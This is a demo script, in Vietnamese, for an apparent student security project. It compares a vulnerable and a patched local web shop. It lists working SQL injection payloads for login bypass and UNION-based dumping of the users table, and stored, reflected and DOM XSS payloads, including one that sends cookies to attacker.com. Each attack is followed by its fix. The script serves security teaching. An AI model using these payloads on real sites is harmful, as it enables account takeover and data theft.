# 🎬 DEMO SCRIPT — Kịch Bản Demo Đồ Án An Toàn Thông Tin

> **Thời gian demo:** ~20-30 phút  
> **Yêu cầu:** Lab đang chạy (xem LAB_SETUP.md)  
> **Mở sẵn:** 2 tab browser — port 3000 (đỏ) và port 3001 (xanh)

---

## 📋 Tổng Quan 4 Bước Demo

| Bước | Nội dung | Thời gian |
|---|---|---|
| 1 | Thiết lập môi trường Lab, giới thiệu hệ thống | 3-5 phút |
| 2 | Demo khai thác SQL Injection (3 điểm) | 8-10 phút |
| 3 | Demo khai thác XSS (3 loại) | 8-10 phút |
| 4 | Demo phòng thủ trên phiên bản Secure | 5-7 phút |

---

## Bước 1: Thiết Lập Môi Trường Lab

### 1.1 Khởi động hệ thống
```bash
cd ceh-web-lab
docker-compose up -d
docker-compose ps   # Xác nhận cả 3 container đang chạy
```

### 1.2 Giới thiệu 2 phiên bản
- Mở browser, vào `http://localhost:3000` → Chỉ banner đỏ "⚠️ VULNERABLE"
- Mở tab mới, vào `http://localhost:3001` → Chỉ banner xanh "✅ SECURE"
- So sánh: **cùng giao diện, cùng database, khác cách xử lý input**

### 1.3 Xem database để chứng minh
```sql
-- Kết nối MySQL (qua Docker)
docker exec -it shopvn_db mysql -u root -prootpassword shopvn

-- Xem bảng users (plain-text passwords)
SELECT id, username, password, role FROM users;
```

> 📸 **Chụp ảnh:** Màn hình MySQL với bảng users hiển thị plain-text password

---

## Bước 2: Demo SQL Injection

### Kịch Bản 2.1 — SQLi Login (Authentication Bypass)

**Mục tiêu:** Đăng nhập vào tài khoản admin mà không biết mật khẩu

**Trang cần mở:** `http://localhost:3000/login`

**Dữ liệu nhập:**
```
Username: admin'--
Password: batky123
```

**Kết quả trước khi vá (Port 3000):**
- ✅ Đăng nhập thành công! Chuyển về trang chủ với quyền admin
- Console server in ra query đã bị inject:
```sql
SELECT * FROM users WHERE username = 'admin'-- ' AND password = 'batky123'
-- Phần '-- ' comment hóa điều kiện password!
```

> 📸 **Chụp ảnh:** Form login với payload, sau đó trang chủ hiện "Xin chào admin"

**Payload 2: Lấy tất cả users**
```
Username: ' OR '1'='1'--
Password: batky123
```
→ Đăng nhập với user đầu tiên trong DB (thường là admin)

**Cách vá (giải thích):**
```javascript
// ❌ Code lỗi (app-vulnerable/app.js)
const query = `SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`;

// ✅ Code đã vá (app-secure/app.js)
const query = 'SELECT * FROM users WHERE username = ?';
db.query(query, [username], callback);
```

**Kết quả sau khi vá (Port 3001):**
- Vào `http://localhost:3001/login`
- Nhập payload `admin'--` → **Hiện lỗi "Sai tài khoản hoặc mật khẩu!"**
- MySQL tìm username = `admin'--` (chuỗi literal) → không tìm thấy

> 📸 **Chụp ảnh:** Port 3001 với cùng payload, thông báo đăng nhập thất bại

---

### Kịch Bản 2.2 — SQLi Search (Data Extraction — Union-based)

**Mục tiêu:** Trích xuất toàn bộ bảng users qua ô tìm kiếm

**Trang cần mở:** `http://localhost:3000/search`

**Payload SQLi:**
```
%' UNION SELECT 1,2,username,password,email,full_name,role,8,9,10 FROM users-- -
```

**Hoặc dán thẳng vào URL:**
```
http://localhost:3000/search?q=%25' UNION SELECT 1,2,username,password,email,full_name,role,8,9,10 FROM users-- -
```

**Kết quả trước khi vá:**
- Trang hiển thị "sản phẩm" nhưng thực ra là **username và password của tất cả users**!
- Console server in ra query bị inject

> 📸 **Chụp ảnh:** Trang kết quả tìm kiếm hiển thị dữ liệu users thay vì sản phẩm

**Kết quả sau khi vá (Port 3001):**
- Vào `http://localhost:3001/search` với cùng payload
- Trang hiển thị "Không tìm thấy kết quả" — không lộ dữ liệu

---

### Kịch Bản 2.3 — SQLi Product ID (Union-based via URL)

**Trang cần mở:**
```
http://localhost:3000/product/0 UNION SELECT 1,2,username,password,email,full_name,role,8,9,10,11 FROM users-- -
```

**Kết quả:** Trang chi tiết sản phẩm hiển thị dữ liệu bảng users

**Kết quả sau khi vá (Port 3001):**
```
http://localhost:3001/product/0 UNION SELECT ...
```
→ Trả về HTTP 400: "ID sản phẩm không hợp lệ!" — vì `param('id').isInt()` từ chối chuỗi này

---

## Bước 3: Demo XSS

### Kịch Bản 3.1 — Stored XSS (Bình Luận Sản Phẩm)

**Mục tiêu:** Nhúng JavaScript vào comment — lây lan cho tất cả người xem

**Trang cần mở:** `http://localhost:3000/product/1`

**Bước thực hiện:**
1. Cuộn xuống phần "Viết Đánh Giá"
2. Điền tên: `Attacker`
3. Trong ô **Nội dung bình luận**, nhập:
```html
<script>alert('Stored XSS - Mọi người xem trang này đều bị!')</script>
```
4. Nhấn **Gửi Đánh Giá**
5. Trang reload → **Alert popup xuất hiện ngay lập tức!**

**Payload nâng cao (đánh cắp cookie):**
```html
<script>
var img = new Image();
img.src = 'http://attacker.com/steal?cookie=' + document.cookie;
</script>
```

**Kết quả:** Bất kỳ user nào (kể cả admin) vào trang sản phẩm này đều bị tấn công!

> 📸 **Chụp ảnh:** Alert popup xuất hiện khi vào trang sản phẩm

**Kết quả sau khi vá (Port 3001):**
- Vào `http://localhost:3001/product/1`
- Nhập cùng payload vào comment
- Sau khi submit → **Comment hiển thị như text:** `<script>alert('XSS!')</script>`
- Script KHÔNG được thực thi

> 📸 **Chụp ảnh:** Comment hiển thị payload như text thuần, không có alert

---

### Kịch Bản 3.2 — Reflected XSS (Tìm Kiếm)

**Mục tiêu:** Script thực thi ngay khi người dùng click link độc hại

**URL tấn công (dán vào browser):**
```
http://localhost:3000/search?q=<script>alert('Reflected XSS!')</script>
```

**Hoặc URL-encoded:**
```
http://localhost:3000/search?q=%3Cscript%3Ealert%28%27Reflected+XSS%27%29%3C%2Fscript%3E
```

**Kết quả:** Alert popup xuất hiện ngay khi trang load

**Payload với img tag (bypass khi script bị chặn):**
```
http://localhost:3000/search?q=<img src=x onerror=alert('XSS via img!')>
```

> 📸 **Chụp ảnh:** URL trong địa chỉ bar, alert popup

**Kết quả sau khi vá (Port 3001):**
```
http://localhost:3001/search?q=<script>alert('XSS!')</script>
```
→ Trang hiển thị: `Kết quả tìm kiếm cho: "<script>alert('XSS!')</script>"` — như text thường, không thực thi

---

### Kịch Bản 3.3 — DOM-based XSS (URL Hash)

**Trang cần mở:**
```
http://localhost:3000/welcome#<img src=x onerror=alert('DOM XSS!')>
```

**Kết quả:** Alert popup xuất hiện — xảy ra hoàn toàn phía client, **server không thấy payload**!

> 📸 **Chụp ảnh:** URL hash trong browser, alert popup, Network tab không thấy payload trong request

**Kết quả sau khi vá (Port 3001):**
```
http://localhost:3001/welcome#<img src=x onerror=alert('DOM XSS!')>
```
→ Trang hiển thị text: `Xin chào, <img src=x onerror=alert('DOM XSS!')>!` — không thực thi

---

## Bước 4: Demo Phòng Thủ — Kiểm Tra Bản Secure

### 4.1 Checklist kiểm tra

| Tấn công | Port 3000 (Vulnerable) | Port 3001 (Secure) |
|---|---|---|
| Login: `admin'--` | ✅ Bypass thành công | ❌ Đăng nhập thất bại |
| Login: `' OR '1'='1'--` | ✅ Lấy user đầu tiên | ❌ Đăng nhập thất bại |
| Search UNION SQLi | ✅ Lộ bảng users | ❌ Không tìm thấy kết quả |
| Product ID SQLi | ✅ Lộ dữ liệu users | ❌ HTTP 400 Bad Request |
| Stored XSS comment | ✅ Alert popup | ❌ Hiển thị text |
| Reflected XSS search | ✅ Alert popup | ❌ Hiển thị text |
| DOM XSS hash | ✅ Alert popup | ❌ Hiển thị text |

### 4.2 Kiểm tra HTTP Headers (Helmet.js)

Mở Chrome DevTools → Network → Click trang bất kỳ trên port 3001 → Headers:

```
Content-Security-Policy: default-src 'self'; script-src 'self'; ...
X-Frame-Options: SAMEORIGIN  
X-Content-Type-Options: nosniff
Strict-Transport-Security: max-age=15552000
```

> 📸 **Chụp ảnh:** DevTools → Network → Response Headers của port 3001

### 4.3 Kiểm tra Cookie

Trên port 3000 sau khi đăng nhập:
- DevTools → Application → Cookies → `user` cookie → httpOnly: ❌ KHÔNG có

Trên port 3001 sau khi đăng nhập:
- DevTools → Application → Cookies → `connect.sid` session → httpOnly: ✅ CÓ

---

*Xem [SECURITY_ANALYSIS.md](SECURITY_ANALYSIS.md) để phân tích kỹ thuật chi tiết.*
